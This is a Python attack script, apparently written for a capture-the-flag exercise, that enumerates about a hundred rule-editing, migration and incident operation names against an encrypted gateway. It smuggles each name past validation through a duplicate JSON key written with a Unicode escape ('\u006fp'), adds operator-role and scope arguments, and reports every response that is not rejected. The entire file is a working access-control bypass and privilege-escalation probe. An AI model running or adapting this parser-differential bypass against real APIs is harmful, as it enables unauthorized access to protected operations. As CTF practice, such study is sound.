#!/usr/bin/env python3
"""Rule-editing / migration / review-write themed op names via escaped-key bypass, with args."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

NAMES = ["update_rule","edit_rule","set_rule","add_rule","create_rule","delete_rule","remove_rule",
 "save_rule","save_rules","update_rules","edit_rules","write_rules","replace_rules","apply_rules",
 "reload_rules","import_rules","export_rules","load_rules","get_rules","list_rules","rule_update",
 "rule_edit","rule_create","rule_delete","rules.update","rules.edit","rules.create","rules.delete",
 "rules.write","rules.list","rules.get","rules.reload","rules.apply","rules.import","rules.export",
 "admin.rules","operator.rules","rotate_rules","migrate_rules","rules_migrate","migrateV2",
 "migrate_to_v2","upgrade_v2","upgradeV2","upgrade","v3","rules_v3","v2_migrate","switch_v2",
 "enable_v2","set_version","set_transport","transport_v2","protocol_v2","rules_hand_edit",
 "dont_hand_edit","annotate","annotation","annotations","add_annotation","add_note","note","notes",
 "comment","comments","review_note","incident_note","acknowledge","ack","resolve","close_incident",
 "open_incident","reopen","assign","escalate_incident","incident_ack","review_ack","rule","rules",
 "rule_engine","eval_rule","test_rule","run_rule","apply_rule","enforce","enforce_rules","policy",
 "policies","write","edit","modify","mutate"]

ARGS = {"name": "R0000", "id": "R0000", "rule": "R0000", "rule_id": "R0000", "ruleId": "R0000",
        "action": "log", "channel": "ops", "metric": "cpu.load", "value": 1, "severity": "med",
        "owner": "netops", "enabled": True, "q": "cpu", "text": "test", "data": "test",
        "role": "operator", "scope": "operator", "access": "oa", "operator": True}

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200: return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j: return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"])).decode()[:300]

def main():
    g = gw.Gateway(); g.boot()
    hits = 0
    for name in NAMES:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(ARGS) + '}').encode()
        try:
            st, body = call_raw(g, pt)
        except Exception as e:
            print("EXC", name, str(e)[:60], flush=True); time.sleep(1.0); continue
        if not (st == 400 and "bad envelope" in body):
            hits += 1; print("HIT!!!", name, "=>", st, body[:250], flush=True)
        time.sleep(0.55)
    print("done hits", hits, "of", len(NAMES), flush=True)

if __name__ == '__main__':
    main()
